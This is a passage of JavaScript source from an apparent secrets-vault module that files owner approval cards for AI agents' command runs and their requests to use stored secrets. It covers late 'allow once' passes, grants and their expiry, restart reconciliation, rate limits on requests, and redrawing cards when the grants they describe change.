  /** The 60 s lapsed with no answer: the agent's run is refused ask_expired (the COMMAND settles), but the For-you item / the chat decision row stays OPEN as a `late` card the owner may still allow (one run) or deny for 24 h. */
  function goLate(q) {
    if (!asks.has(q.askId)) return;
    asks.delete(q.askId); if (byPair.get(q.pair) === q.askId) byPair.delete(q.pair);
    try { timers.clear(q.timer); } catch { }
    const lateAt = now(), until = lateAt + LATE_TTL_MS, shapeId = shapeIdOf(q.key);
    const lq = { askId: q.askId, pair: q.pair, scope: q.scope, conv: q.conv, askedAt: q.askedAt, namedAt: q.namedAt, key: q.key, exactKey: q.exactKey, exactParts: q.exactParts || null, entries: q.entries, who: q.who, head: q.head, detail: q.detail, todoId: q.todoId, sessionKey: q.sessionKey, shapeId, lateAt, until, timer: null };
    lateAsks.set(q.askId, lq); latePair.set(q.pair, q.askId);
    lateByShape.set(`${q.sessionKey || 'vault'}\n${shapeId}`, q.askId);   // round 23: index by (session, shape) so a re-run after a RESTART finds the one open late card (the one-card bound), not a second
    lq.timer = timers.set(() => removeLate(lq, 'expired', 'vault'), LATE_TTL_MS); lq.timer?.unref?.();
    reshapeLate(q.todoId, q.askId, { lateAt, shapeId, until });
    log(`${convWord(q)}: the run card for \`${q.head}\` got no answer in 60 s — kept as a late card (allow = one run) for 24 h`);
    try { q.resolve({ outcome: 'expired', askId: q.askId }); } catch { }
  }
  function removeLate(lq, outcome, by = 'user') {
    if (!lateAsks.has(lq.askId)) return false;
    lateAsks.delete(lq.askId); if (latePair.get(lq.pair) === lq.askId) latePair.delete(lq.pair);
    const sk = `${lq.sessionKey || 'vault'}\n${lq.shapeId}`; if (lateByShape.get(sk) === lq.askId) lateByShape.delete(sk);
    try { timers.clear(lq.timer); } catch { }
    if (outcome && lq.todoId && userTodos) { try { const it = userTodos.get?.(lq.todoId); if (it && it.status === 'open') { if (typeof userTodos.resolveAnswered === 'function') userTodos.resolveAnswered([lq.todoId], outcome, lateItemFact(by)); else userTodos.setStatus(lq.todoId, 'done', outcome); } } catch { } }
    return true;
  }
  function restartLate(lq) {   // round 23: a second run while the late card is open does NOT extend the 24 h — it counts from the FIRST expiry (an agent retrying can't keep the card alive forever). The ONE card is simply re-asked (ask_pending); its timer and expiresAt are left as they are.
    reshapeLate(lq.todoId, lq.askId, { lateAt: lq.lateAt, shapeId: lq.shapeId, until: lq.until });
  }
  function consumeLate(pair) { lateOnce.delete(pair); }
  /** B-3fb5: an entry its person's door DELETED (an agent's own entry — its name may be minted again): what this door remembers
   *  by its id goes with it — the host passes the owner gave its value, a late «allow once» over a run that named it, an open
   *  late card naming it (settled «ask-over»: an Allow there would pass a value minted later under that name) and the ended-grant
   *  words — so nothing of the old entry carries over to a new one. Memory only (a lock clears every one of them all the same). */
  // B-0830 U3a (b), 主开发 r6120: the SAME door ends every approval this door holds IN MEMORY for an entry the owner DECRYPTED
  // (`why: 'revoked'`): the request's once and timed replies, the 8-hour «always», a run card's once on this unlock (`seen`), the
  // late once and its open cards, the host passes. The entry is NOT gone: no «deleted» mark, its ended words and its standing
  // grants (the use-grants road, durable) stay. Those conversations meet their card again at their next run.
  function forgetEntry(id, { why = 'deleted' } = {}) {
    const key = String(id || '');
    const del = why === 'deleted';
    let dropped = 0;
    for (const [k, p] of [...hostPasses]) if (p && p.id === key) { hostPasses.delete(k); dropped++; }
    for (const [pair, lp] of [...lateOnce]) if (lp && (lp.entries || []).includes(key)) { lateOnce.delete(pair); dropped++; }
    for (const lq of [...lateAsks.values()]) if ((lq.entries || []).includes(key)) { removeLate(lq, 'ask-over', 'vault'); dropped++; }
    // r1700 (2): a LIVE grant to the entry ends HERE, its record too — «deleted», its own word (r1825; the record reads «ended HH:MM»);
    // a once-grant whose run is in flight: «used» at its spend when its run RAN, the delete's word when it comes back burned (r1825).
    // A later restart writes no end for an entry that no longer exists, and `uses` offers no «ask again» for it
    if (del) { goneAt.delete(key); goneAt.set(key, now()); while (goneAt.size > ENDED_MAX) goneAt.delete(goneAt.keys().next().value); }
    for (const [p, g] of [...grants]) if (g && Array.isArray(g.entries) && g.entries.includes(key)) { grants.delete(p); grantEnded(g, why); dropped++; }
    for (const [p, g] of [...shortAlways]) if (g && Array.isArray(g.entries) && g.entries.includes(key)) { shortAlways.delete(p); grantEnded(g, why); dropped++; }
    for (const g of [...inFlight]) if (g && Array.isArray(g.entries) && g.entries.includes(key)) { if (g.ran) grantEnded(g, 'used'); else if (!g.pendingEnd) g.pendingEnd = { by: why, at: now() }; dropped++; }
    for (const [p, x] of [...seen]) if (x && Array.isArray(x.entries) && x.entries.includes(key)) { seen.delete(p); dropped++; }   // (the read) a shape the owner allowed once this unlock — as the OFF takes it: never a value pasted later under the name
    if (!del) return { ok: true, dropped };   // r6120: a decrypt stops here — the ended words, the «deleted» marks and the standing road's cards stay
    let gone = 0; for (const [p, e] of [...endedGrants]) if (e && e.id === key && endedGrants.delete(p)) gone++;
    if (endsHold.held()) markGone(goneEntriesHeld, key);   // r3230's reader table: its end in the held file never comes back at the lift
    if (gone) endsSave();
    try { alwaysTakenBack(key, 'deleted'); } catch { }   // (r1834's reads) the cards of the use-grants road whose grant went with the entry's row (the delete drops the row first): «deleted» — the «Always» cards and the 1-hour ones
    return { ok: true, dropped };
  }
  /** The owner answers a LATE card (src/routes/vault.js, people only). `once` writes a one-run pass the next identical run consumes (no reauth — «allow once» never needed it, and a late card offers no «always»); `deny` settles it; a locked vault is vault_locked as today. */
  function answerLate(lq, { answer: a, reauthed = false, by = 'user' }) {
    if (!['once', 'deny'].includes(a)) return { ok: false, code: a === 'always' ? 'always_not_offered' : a === 'window' ? 'window_not_offered' : 'bad_answer' };   // r7: a late card offers neither «Always» nor «Allow for 1 hour» (r5's law)
    if (vaultState() !== 'unlocked') { removeLate(lq, 'vault_locked', 'vault'); return { ok: false, code: 'vault_locked' }; }
    if (lq.todoId && userTodos && typeof userTodos.get === 'function') { let it = null; try { it = userTodos.get(lq.todoId); } catch { } if (!(it && it.status === 'open' && it.action && it.action.type === ACTION_TYPE && it.action.askId === lq.askId && it.action.late && String(it.detail || '') === String(lq.detail || ''))) { removeLate(lq, null); return { ok: false, code: 'ask_changed' }; } }   // the belt: still the open late card for this ask, its detail the very text shown
    if (lq.conv && !askerRuns(lq)) { removeLate(lq, 'conversation-gone', 'vault'); return { ok: false, code: 'conversation_gone' }; }   // round 23 + round 25 (minor 6c): the asking conversation ended — a late answer mints nothing; the item settles 'conversation-gone' (decidedBy null — a person did not deny it), the end wake-approve-card reads, never 'denied'
    if (a === 'deny') { removeLate(lq, 'denied', by); return { ok: true, outcome: 'denied' }; }
    if (lq.pair && lq.key) lateOnce.set(lq.pair, { until: now() + LATE_TTL_MS, at: now(), entries: lq.entries || [], askId: lq.askId, exactKey: lq.exactKey || null, parts: lq.exactParts || null, by: String(by).slice(0, 40) });   // round 23: the one-run pass carries the EXACT command's digest — the next run spends it only if its digest matches (never a different command of the same shape). A reregistered-after-restart lq has no key (its shape is gone) ⇒ no pass minted — the next run shows a fresh card (fails safe, never over-permits)
    removeLate(lq, 'allowed', by);
    audit('vault-run-late-answer', { by: String(by).slice(0, 40), conv: lq.conv, shapeId: lq.shapeId, outcome: 'allowed', minted: !!(lq.pair && lq.key) });
    return { ok: true, outcome: 'late-allowed', ...(lq.pair && lq.key ? {} : { note: 'the card survived a restart; the next run shows a fresh card' }) };
  }
  function reregisterLate(it) {   // boot reconcile keeps a late card: re-register a minimal in-memory ask so the owner may still deny it or it expires at 24 h (a late allow cannot mint a pass without the shape key, which died with the old process — it fails safe)
    const askId = String(it.action.askId || ''); if (!askId || lateAsks.has(askId)) return;
    const until = (typeof it.expiresAt === 'number' && it.expiresAt > now()) ? it.expiresAt : now() + LATE_TTL_MS;
    const sessionKey = it.sessionKey || 'vault', shapeId = String(it.action.shapeId || '');
    const lq = { askId, pair: null, conv: null, key: null, exactKey: null, entries: [], who: it.sessionName || '', head: '', detail: String(it.detail || ''), todoId: it.id, sessionKey, shapeId, lateAt: Number(it.action.lateAt) || now(), until, timer: null, restartLost: true };
    lateAsks.set(askId, lq); lateByShape.set(`${sessionKey}\n${shapeId}`, askId);   // round 23: the ONE-card bound holds across a restart — a re-run of this shape re-asks THIS card (ask_pending), never a second
    lq.timer = timers.set(() => removeLate(lq, 'expired', 'vault'), Math.max(1, until - now())); lq.timer?.unref?.();
    // round 23: a restart dropped the card's shape key, so a late allow cannot mint a pass (fails safe — the next run shows a fresh card). SAY it on the card (action.restartLost) so the owner is not surprised that «allow» did not let the waiting run through.
    try { if (userTodos && typeof userTodos.reshapeItems === 'function') userTodos.reshapeItems((x) => { if (x.id !== it.id || !x.action || x.action.type !== ACTION_TYPE || String(x.action.askId || '') !== askId) return false; x.action = { ...x.action, restartLost: true }; return true; }); } catch { }
  }
  /** Boot: a LIVE card a previous process filed can never be answered (the run it held died with it); a LATE card is KEPT (the owner may still allow one run). */
  function reconcile() {
    if (!userTodos) return 0;
    if (userTodos.isHeldUnread?.()) { userTodos.whenRead(() => { const n = reconcile(); if (n) log(`${n} run card(s) from before the restart resolved expired (at For you's read)`); }, 'the vault run cards reconcile'); return 0; }   // B-44f3: For you held unread — its list is empty because it is unread: the pass judges the FILE, at the read
    let n = 0;
    const before = (it) => !!it && !!it.action && !!it.action.saving && !!it.action.saving.fact && (it.action.type === ACTION_TYPE && !asks.has(it.action.askId) || it.action.type === REQUEST_TYPE && !requests.has(it.action.askId));   // B-574d: the hub ended while its right was on its way
    try { const open = (userTodos.snapshot?.() || {}).open || [], given = open.filter(before).map((it) => it.action.saving); for (const it of open) if (it && it.action) {
      if (before(it)) {   // the rows this start reads say what became of it; one that cannot be read says nothing, and the card waits for the next start (the grants are read once a start)
        const { as, fact, at } = it.action.saving, kept = landedAs(fact, given.filter((s) => s !== it.action.saving && Number(s.at) >= Number(at)).map((s) => s.fact)); if (kept === null) continue;
        if (kept) endKept(it.id, String(as), fact); else if (it.action.type === ACTION_TYPE) endItem(it.id, 'allowed', lostFact(fact, fact.windowFor ? 'window' : 'always')); else endItem(it.id, 'vault_locked');
        n++;
      }
      else if (it.action.type === ACTION_TYPE && !asks.has(it.action.askId)) { if (it.action.late) reregisterLate(it); else { try { userTodos.setStatus(it.id, 'done', 'ask-expired'); n++; } catch { } } }
      else if (it.action.type === REQUEST_TYPE && !requests.has(it.action.askId)) { try { userTodos.setStatus(it.id, 'done', 'vault_locked'); n++; } catch { } }
    } } catch (e) { log(`run card reconcile failed: ${e.message}`); }
    try { for (const it of (userTodos.snapshot?.() || {}).open || []) if (it && it.sessionKey === VAULT_INBOX_KEY && !it.action && it.text === ASKING_TEXT && it.id !== asking.id) userTodos.setStatus(it.id, 'done', 'vault'); } catch { }   // B-4934: a previous process's «N are asking» (its requests died with it)
    return n;
  }
  const shapeIdOf = (key) => crypto.createHash('sha256').update(String(key)).digest('hex').slice(0, 16);
  // round 23 (MAJOR, over-permit): the EXACT command a late «allow once» pass is for — the card promised «its next run of THIS command»,
  // not every run of the shape (the shape key abstracts positionals, so curl …/api/stat and curl …/api/DELETE-everything share it). This
  // digest pins the literal argv + the folder + the plain env + the entry set; the next run spends the pass only if its digest matches.
  const exactKeyOf = (spec, place) => crypto.createHash('sha256').update(JSON.stringify([cmdText(spec.argv), String(place == null ? '' : place), (spec.plainEnv || []).map((e) => `${e.name}=${e.value}`).sort(), (spec.refs || []).map((r) => r.ref).sort()])).digest('hex').slice(0, 32);
  // round 25 (minor 6b): the exactKey's RAW parts (stored on a late pass) so a near-identical rerun can NAME the one dimension that differs from the last late-allowed command
  const exactPartsOf = (spec, place) => ({ argv: cmdText(spec.argv), place: String(place == null ? '' : place), env: (spec.plainEnv || []).map((e) => `${e.name}=${e.value}`).sort(), refs: (spec.refs || []).map((r) => r.ref).sort() });
  function whyAgainOf(prev, cur) {   // the ONE difference → a CODE the client renders (VR.WHY_AGAIN); env carries the changed var name
    if (!prev) return null;
    if (prev.place !== cur.place) return { code: 'folder' };
    if (JSON.stringify(prev.env) !== JSON.stringify(cur.env)) { const chg = cur.env.find((x) => !prev.env.includes(x)) || prev.env.find((x) => !cur.env.includes(x)) || ''; return { code: 'env', name: (chg.split('=')[0] || null) }; }
    if (JSON.stringify(prev.refs) !== JSON.stringify(cur.refs)) return { code: 'secret-set' };
    if (prev.argv !== cur.argv) { const norm = (a) => a.replace(/\s+/g, ' ').trim(); const w = (a) => a.trim().split(/\s+/); if (norm(prev.argv) === norm(cur.argv)) return { code: 'arg-space' }; if (w(prev.argv).slice().sort().join('\u0000') === w(cur.argv).slice().sort().join('\u0000')) return { code: 'arg-order' }; return { code: 'args' }; }   // round 26 (minor): arg-space (same tokens + order, only spacing differs) is tested BEFORE arg-order (same token SET, different order) — a spacing-only rerun has equal sorted lists too, so order-first made 'arg-space' unreachable
    return null;
  }

  // ── THE REQUEST AND ITS GRANT (lane vault-manual-and-lock — design q-043 D4: `vibespace-vault request <entry> --for "<why>"`) ──
  /** THIS conversation as the use law spells it (its `conv` — the session's registered id; a mint's scope) — the run's own
   *  card / «always» keep the conversation's id (a fork's that waits: `itself`). */
  const scopeOf = (caller) => String((caller && (caller.scope || caller.conversationId)) || '');
  /** A live grant of `id` to `scope` — or null (an expired one goes). */
  function grantOf(scope, id) {
    const p = pairOf(scope, id), g = grants.get(p);
    if (!g) return null;
    if (!(g.until > now())) { grants.delete(p); grantEnded(g, 'time'); return null; }
    return g;
  }
  /** lane vault-entry-description: an entry's DESCRIPTION on the owner's request cards — under its name, what it is for (a
   *  description the owner wrote before the rule is the owner's: the owner's card shows it too). */
  // r3 (MAJOR — the acceptance of acf24771a): the card is filed under the ASKING conversation, which reads its own items
  // (`vibespace-ask list`) — so a description reaches it only through THE guarded accessor; a private one is said as such
  const noteOfRow = (row) => (PW.privateNoteOf(row) ? { hidden: true } : PW.sharedNoteOf(row));
  const noteLine = (r) => (r.note && r.note.hidden ? [{ key: 'What it is: only you read its description (in the Vault window)' }] : r.note ? [{ key: 'What it is: {note}', params: { note: r.note } }] : []);
  const requestWords = (r) => [
    { key: 'Secret: {label} — {ref}', params: { label: r.label, ref: r.ref } },
    ...noteLine(r),
    { key: 'What for, in the agent\'s words: {purpose}', params: { purpose: r.purpose } },
    { key: 'Allow once: its next run with this secret (within 8 hours). For 8 hours: every run with it. Both ask for the second password, as «Usable by agent runs» does; a new kind of command still shows you its card first, and locking the vault ends the grant.' },
    { key: 'To let every conversation use it, turn on «Usable by agent runs» on its row in ⚙ System ▸ Vault….' },
  ];
  const fill = (l) => l.key.replace(/\{(\w+)\}/g, (m, k) => (l.params && l.params[k] != null ? String(l.params[k]) : m));
  /** `fact` (r4): the PERSON's mark — the answer came through THE person verdict (src/routes/vault.js `person`), so the item's
   *  record says «allowed by you for 8 h · 09:41» (resolvedFact {decidedBy: 'person', decidedAt}). */
  function settleRequest(q, outcome, why = outcome, fact = null) {
    if (!requests.has(q.askId)) return false;
    if (outcome === 'denied') askerRuns(q);   // row B-0b2c: the quiet minutes are the asker's, also where the card was closed elsewhere
    requests.delete(q.askId);
    if (reqByPair.get(q.pair) === q.askId) reqByPair.delete(q.pair);
    settled.set(q.askId, 'settled');
    while (settled.size > SETTLED_MAX) settled.delete(settled.keys().next().value);
    if (q.todoId && userTodos) { try { const it = userTodos.get?.(q.todoId); const by = outcome === 'vault_locked' ? 'vault_locked' : outcome === 'changed' ? 'ask-changed' : outcome; if (it && it.status === 'open') { if (fact && typeof userTodos.resolveAnswered === 'function') userTodos.resolveAnswered([q.todoId], by, fact); else userTodos.setStatus(q.todoId, 'done', by); } } catch (e) { notEnded(q.todoId, outcome, e); } }
    if (outcome === 'denied') { reqQuiet.set(q.quietPair || q.pair, now() + REQUEST_QUIET_MS); for (const [p, u] of reqQuiet) if (!(u > now())) reqQuiet.delete(p); }   // r2 (MINOR 6): a standing ask's quiet is its (conversation, entry) pair — every kind, every scope
    log(`${convWord(q)}: the request for ${q.ref} ${outcome}${why !== outcome ? ` (${why})` : ''}`);
    askingLine();
    return true;
  }
  /** B-4934: the owner's tray says how many conversations hold open requests once there are more than 8 — ONE Vault notice,
   *  re-worded in place as the count moves (its English text is the store's dedupe key; N rides its words), closed at 8 or
   *  fewer. Set aside by the owner, it stays quiet until the count falls to 8 or fewer. */
  function askingLine() {
    if (!userTodos || asking.batch) return;
    const n = new Set([...requests.values()].map((x) => x.scope)).size;
    const it = asking.id ? (() => { try { return userTodos.get(asking.id); } catch { return null; } })() : null;
    if (n <= ASKING_LINE_OVER) {
      if (it && it.status === 'open') { try { userTodos.setStatus(it.id, 'done', 'vault'); } catch { } }
      asking = { id: null, n: 0, quiet: false, batch: false };
      return;
    }
    if (it && it.status !== 'open' && it.resolvedBy !== 'vault') asking.quiet = true;   // dismissed / done by a person
    if (asking.quiet || (it && it.status === 'open' && asking.n === n)) return;
    try {
      const r = userTodos.add(VAULT_INBOX_KEY, { origin: 'vault', kind: 'notice', urgency: 'normal', by: 'agent', sessionName: 'Vault', text: ASKING_TEXT,
        detail: ASKING_DETAIL, i18n: { text: { key: ASKING_KEY, params: { n } }, detail: [{ key: ASKING_DETAIL }] } });
      if (r && r.id) asking = { ...asking, id: r.id, n };
    } catch (e) { log(`the «${n} conversations are asking» line could not be filed: ${e.message}`); }
  }
  /**
   * An AGENT asks the owner for an entry, with its purpose. `caller` as `run` reads it; `entry` = a `vault://` reference;
   * `purpose` = one line. → { ok: true, askId } (ONE For-you ask filed — nothing waits on it) | { ok: true, already: 'open' |
   * 'granted', … } | a named refusal.
   */
  function request({ caller = {}, entry = '', purpose = '', standing = false, hosts = null, command = null, tool = null, cwd = null } = {}) {
    if (caller.job) return named('job_no_use');
    caller = itself(caller);
    const scope = scopeOf(caller);
    if (!scope || !caller.conversationId) return named('unauthorized');
    askersRun([...requests.values()]);   // row B-0b2c: what it asked before, under another id or in another window, is its own still: one open request an entry, one bound
    const st = vaultState();
    if (st === 'not_set_up') return named('vault_not_set_up');
    if (st !== 'unlocked') { try { vault.blocked(VB.actorOf(caller.name), VB.wait('vault-request')); } catch { } return named('vault_locked'); }
    if (caller.remote) return named('device_road_later');
    const raw = String(entry == null ? '' : entry).trim(), why0 = String(purpose == null ? '' : purpose);
    if (raw.length > 1024 || why0.length > 4 * PURPOSE_MAX) return named('request_too_large');
    if (HC.hiddenCharsOf(raw, { max: 1 }).length || HC.hiddenCharsOf(why0, { max: 1 }).length) return named('hidden_chars');
    const ref = VR.parseRef(raw);
    if (!ref) return named('bad_reference');
    const why = why0.replace(/\s+/g, ' ').trim();
    if (!why) return named('purpose_required');
    if (why.length > PURPOSE_MAX) return named('purpose_too_long');
    const said = SS.redactSecrets(why).text;   // the purpose lands in the owner's tray and the audit: a value pasted into it is «redacted»
    const row = rowOf(ref), c = classOf(ref, row);
    if (!c.runnable) return named('entry_has_its_own_door', { ref: ref.ref, door: c.door, words: `${VR.WORDS.entry_has_its_own_door}: ${c.door}` });
    if (!row) return named('entry_unknown', { ref: ref.ref });
    const sc = VR.agentScopeOf(ref), whose = sc ? whoseOf(caller, [ref], () => row)(ref) : '';
    if (whose === 'own') { const pv = row.provenance || {}; return { ok: true, already: 'own', ref: ref.ref, ...(pv.prov === 'minted' ? { minted: true, for: VR.forHostOf(pv.forHost) } : {}) }; }   // lane vault-agent-own: what it stored itself is its own to use — nothing to ask (round 2: a MINTED one still asks off its host)
    if (sc) return named(notOwnCode(whose), { ref: ref.ref });   // another conversation's own entry is its own
    if (standing === true) return requestStanding({ caller, scope, ref, row, said, hosts, command, tool, cwd });   // lane vault-standing-request
    const pair = pairOf(scope, ref.id);
    const g = grantOf(scope, ref.id);
    if (g) return { ok: true, already: 'granted', ref: ref.ref, once: g.once, until: g.until };
    const d = load();
    if (d && d.runnable.has(ref.id)) return { ok: true, already: 'open', ref: ref.ref };
    const up = reqByPair.get(pair);
    if (up && requests.has(up)) return named('request_pending', { ref: ref.ref });
    const qu = reqQuiet.get(pair);
    if (qu && qu > now()) return named('request_quiet', { ref: ref.ref, until: new Date(qu).toISOString() });
    const askers = new Set([...requests.values()].map((x) => x.scope));
    if ([...requests.values()].filter((x) => x.scope === scope).length >= REQUESTS_PER_CALLER) return named('too_many_requests');
    if (!askers.has(scope) && askers.size >= REQUEST_CALLERS_MAX) return named('too_many_askers');   // B-4934: a conversation already asking is never refused for others' asks
    const askId = randomBytes(16).toString('hex');
    const who = String(VB.actorName(caller.name, 'a conversation')).slice(0, 80);
    const q = { askId, pair, scope, conv: caller.conversationId, sessionKey: caller.sessionKey || null, who, ref: ref.ref, id: ref.id, label: String(row.label || ref.label).slice(0, 120), note: noteOfRow(row), purpose: said, detail: '', askedAt: now(), todoId: null };   // note: lane vault-entry-description (what it is for — the owner decides with it)
    const lines = requestWords(q);
    q.detail = lines.map(fill).join('\n');
    if (q.detail.length > DETAIL_MAX) return named('card_too_long');
    if (userTodos) {
      try {
        const it = userTodos.add(caller.sessionKey || 'vault', {
          origin: 'vault', urgency: 'high', kind: 'action', by: 'agent', sessionName: who,   // NO expiresAt: a request waits for the owner (design D4 — never expires; a lock withdraws it)
          text: `${who} asks to use a stored secret`,
          detail: q.detail,
          i18n: { text: { key: '{who} asks to use a stored secret', params: { who } }, detail: lines },
          action: { type: 'vault-grant-ask', askId },   // = REQUEST_TYPE (spelled for the approval census's grep)
        });
        q.todoId = it && it.id;
      } catch (e) {
        log(`${caller.conversationId || caller.sessionKey || 'a conversation'}: the request could not be filed in For you: ${e.message}`);
        return named('ask_unfiled');
      }
    }
    requests.set(askId, q); reqByPair.set(pair, askId);
    askingLine();
    audit('vault-request', { by: { kind: 'agent', key: caller.sessionKey || null, name: caller.name || null }, conv: scope, entry: ref.ref, purpose: said, askId });
    return { ok: true, askId, ref: ref.ref, todoId: q.todoId || null };   // lane chat-needs-you-card: the item the agent's line names
  }
  /** lane vault-standing-request (the owner 2026-10-30: 「能不能让 agent 自行申请权限 … 我的意思是常驻的，跟我配"谁可以用"等效的权限」):
   *  `request <vault://…> --standing --for "<why>" [--host h,…] [--command "<program> <script>"]` — ONE For-you ask for the
   *  STANDING grant the owner would set on the entry's row («谁可以用…»): this conversation × the hosts (the destinations its
   *  commands connect to) and/or the COMMAND SHAPE (a program whose destination VibeSpace cannot read — the token the run door
   *  reads: the program's real path, the script's real path + the sha256 of its bytes). The owner's Allow (验证是你) writes the
   *  vault-use member (source 'request'), no end — a lock does not end it (the lock refuses the run); ✕ on the row takes it
   *  back. Deny quiets the same ask 10 minutes; the same (conversation, entry, scope) is asked once while open.
   *  → Promise<{ ok, askId } | { ok, already: 'standing' } | a named refusal>. */
  const splitCommand = (s) => { const out = []; let cur = '', q = null, any = false; for (const ch of String(s)) { if (q) { if (ch === q) q = null; else cur += ch; continue; } if (ch === '"' || ch === "'") { q = ch; any = true; continue; } if (ch === '\\') return null; if (/\s/.test(ch)) { if (cur || any) out.push(cur); cur = ''; any = false; continue; } cur += ch; } if (q) return null; if (cur || any) out.push(cur); return out; };
  // r4 (THE ROOT MODEL, B — 主开发: «THE CARD SAYS WHAT THE ROW WILL BE, AT THE PRESS»; the r3 acceptance: the replace words
  // were computed when the card was FILED while the write decided at the PRESS, so a grant written between the two was replaced
  // unnamed — P1, P2 — and a run over several entries named ONE replaced grant — P3). A write touches only the scopes it names
  // (vault-use-grant withMember), so all a card must say about this conversation's grants is a scope of ITS OWN that the write
  // REPLACES (held with another end, or ended). `changesOf` asks the ONE writer what the write WOULD change on EVERY entry
  // (judgeMember: nothing written); the card draws its words from it and keeps their signature; the press asks again with the
  // very write it makes — another signature ⇒ nothing is written, the card is drawn again with the words of now (redrawRun /
  // redrawRequest: `ask_redrawn`) and the owner answers again (what you approve is what runs).
  // → [{id, kind, key, scope, was, expired}] (one per replaced scope, every entry).
  function changesOf(conv, ids, write, whom = null) {   // `whom`: whom this press gives it to; else the one that a card drawn now is drawn for
    if (!useGrants || !conv || !write) return [];
    const principal = write.window ? { kind: 'conversation', key: String(conv) } : holderOf(whom || drawnFor(conv));   // (an hour is that conversation's own)
    const out = [];
    for (const id of ids) {
      let j = null;
      try { j = useGrants.judgeMember(id, principal, write); } catch { j = null; }
      if (!j || !j.ok || !j.changes) continue;   // a write the writer refuses: the press meets the same refusal by name
      for (const r of j.changes.replaced || []) out.push({ id, kind: r.kind, key: r.key, scope: r.kind === 'host' ? r.host : r.kind === 'window' ? 'window' : VUG.commandWords(r.command), was: r.was == null ? null : r.was, expired: !!r.expired });
    }
    return out.sort((x, y) => (`${x.id}\n${x.key}` < `${y.id}\n${y.key}` ? -1 : 1));
  }
  /** row B-5418: WHOM A LASTING ANSWER LETS USE AN ENTRY (src/team-answer.js given): whoever leads, where the lead of a team asked; the conversation itself anywhere else. `for`: that conversation, whose exception the press lifts */
  const whomOf = (conv, who = null, to = null) => (typeof to === 'function' ? to(String(conv), who) : TA.given({ key: conv, name: who, now: placeOf(String(conv)) }));
  /** …AND WHOM THE CARD OF NOW IS DRAWN FOR (row B-5418, 主开发 r18803): the place in its team that the page shows on it, so what the card says it changes is said of the very entry that its press writes */
  const drawnFor = (conv, who = null) => { const now = placeOf(String(conv)); return TA.given({ key: conv, name: who, now, place: TA.wordOf(now) }); };
  const holderOf = (whom) => ({ ...whom.to, for: whom.for });
  const changeSigOf = (list) => JSON.stringify((list || []).map((c) => [c.id, c.kind, c.key, c.was, !!c.expired]));
  /** r4 (D): the audit line's record of what a write DID (standOpen's per-entry `changes` from the ONE writer): per entry, the
   *  scopes it added (+ their end), replaced (+ the old end, the new end, whether the old one had ended) and pruned — scope
   *  words, never a value. */
  const scopeWordOf = (s) => (s.kind === 'host' ? s.host : s.kind === 'window' ? 'window' : VUG.commandWords(s.command));
  const isoOrNull = (t) => (Number(t) > 0 ? new Date(Number(t)).toISOString() : null);
  const auditChangesOf = (list) => (Array.isArray(list) ? list : []).map((c) => ({ entry: c.id, added: (c.added || []).map((s) => ({ scope: scopeWordOf(s), until: isoOrNull(s.until) })), replaced: (c.replaced || []).map((s) => ({ scope: scopeWordOf(s), was: isoOrNull(s.was), until: isoOrNull(s.until), ...(s.expired ? { ended: true } : {}) })), ...(c.pruned && c.pruned.length ? { pruned: c.pruned.map((s) => ({ scope: scopeWordOf(s), was: isoOrNull(s.was) })) } : {}) }));
  const REPLACES_LINE = 'This conversation holds {scope} until {when} — this replaces that grant: {scope} is then held {end}.';
  const REPLACES_NOEND_LINE = 'This conversation holds {scope} with no end — this replaces that grant: {scope} is then held {end}.';
  const REPLACES_ENDED_LINE = 'This conversation\'s grant for {scope} ended {when} — it stays ended; this grants {scope} anew, {end}.';
  const ON_ENTRY_LINE = 'On «{entry}»: {line}';
  // r5 (the r4 acceptance's MAJOR: a card drawn again looked exactly like the old one): its first line says it was drawn again
  const REDRAWN_LINE = 'Drawn again at {time}: what this answer writes changed since the card was first shown — read it again.';
  const END_DAYS = 'for {n} days', END_HOURS = 'for {n} hours', END_NONE = 'with no end';
  const endLineOf = (ms) => (ms == null ? { key: END_NONE } : ms % 86400e3 === 0 ? { key: END_DAYS, params: { n: ms / 86400e3 } } : { key: END_HOURS, params: { n: Math.round(ms / 3600e3) } });
  const entryNameOf = (id) => { try { const ref = VI.parseRef(id), row = ref && rowOf(ref); return String((row && row.label) || (ref && ref.entry) || id).slice(0, 120); } catch { return String(id); } };
  /** THE CARD'S LINES of `list` (changesOf) for a write whose end is `ms` (null = none): one per replaced scope, «On «entry»:»
   *  before each when the card names several entries. → [{key, params}] */
  function changeLines(list, ms, { many = false } = {}) {
    const end = fill(endLineOf(ms));
    return (list || []).map((c) => {
      const l = c.expired ? { key: REPLACES_ENDED_LINE, params: { scope: c.scope, when: new Date(c.was).toISOString(), end } } : c.was == null ? { key: REPLACES_NOEND_LINE, params: { scope: c.scope, end } } : { key: REPLACES_LINE, params: { scope: c.scope, when: new Date(c.was).toISOString(), end } };
      return many ? { key: ON_ENTRY_LINE, params: { entry: entryNameOf(c.id), line: fill(l) } } : l;
    });
  }
  /** r7: the window's FACTS beside the card's «Allow for 1 hour» (foryou-actions runCardOf words them): its end, the entries, the
   *  window of its own each replaces. r8 (MINOR 3): its ONLY words (the card's detail carries none — its own bound,
   *  WINDOW_FACTS_MAX) — so also `switchOn`: the press turns «Usable by agent runs» on for an entry that is off. */
  const windowFactsOf = (list, until, ids, { switchOn = false } = {}) => ({ offered: true, until, entries: ids.map(entryNameOf), changes: (list || []).map((c) => ({ entry: entryNameOf(c.id), until: c.was, ...(c.expired ? { expired: true } : {}) })), ...(switchOn ? { switchOn: true } : {}) });
  /** The same changes as the card's FACTS (foryou-actions words them in the viewer's language). */
  const changeFactsOf = (list, ms, { many = false } = {}) => (list || []).map((c) => ({ scope: c.scope, kind: c.kind, until: c.was, ...(c.expired ? { expired: true } : {}), ...(many ? { entry: entryNameOf(c.id) } : {}), end: ms == null ? { none: true } : ms % 86400e3 === 0 ? { days: ms / 86400e3 } : { hours: Math.round(ms / 3600e3) } }));
  /** r4 (B): the run card re-drawn in place with the words of NOW — its detail (the head and tail it was drawn with, the change
   *  lines between) and its facts, on the open item and the ask alike (THE BELT then reads the same text). r5: MARKED as drawn
   *  again (its first line, `facts.redrawn`), and filed through the For-you store's OWN bounds (userTodos.redrawItem — the facts'
   *  24 KB stub, the detail bound): a card the store cannot re-draw is settled `ask_changed`, never left showing the old words.
   *  → the press's answer. */
  function redrawRun(q, { always: aList0 = null, ms: ms0, window: wList0 = null } = {}) {
    const at0 = now();
    // r7: a card offers up to TWO writing answers («Always» / «Always (this command)», «Allow for 1 hour») — the redraw draws BOTH
    // with the words of now (the one the press compared is passed; the other is asked again) and keeps both signatures
    const byCommand = !!q.command && !q.always;
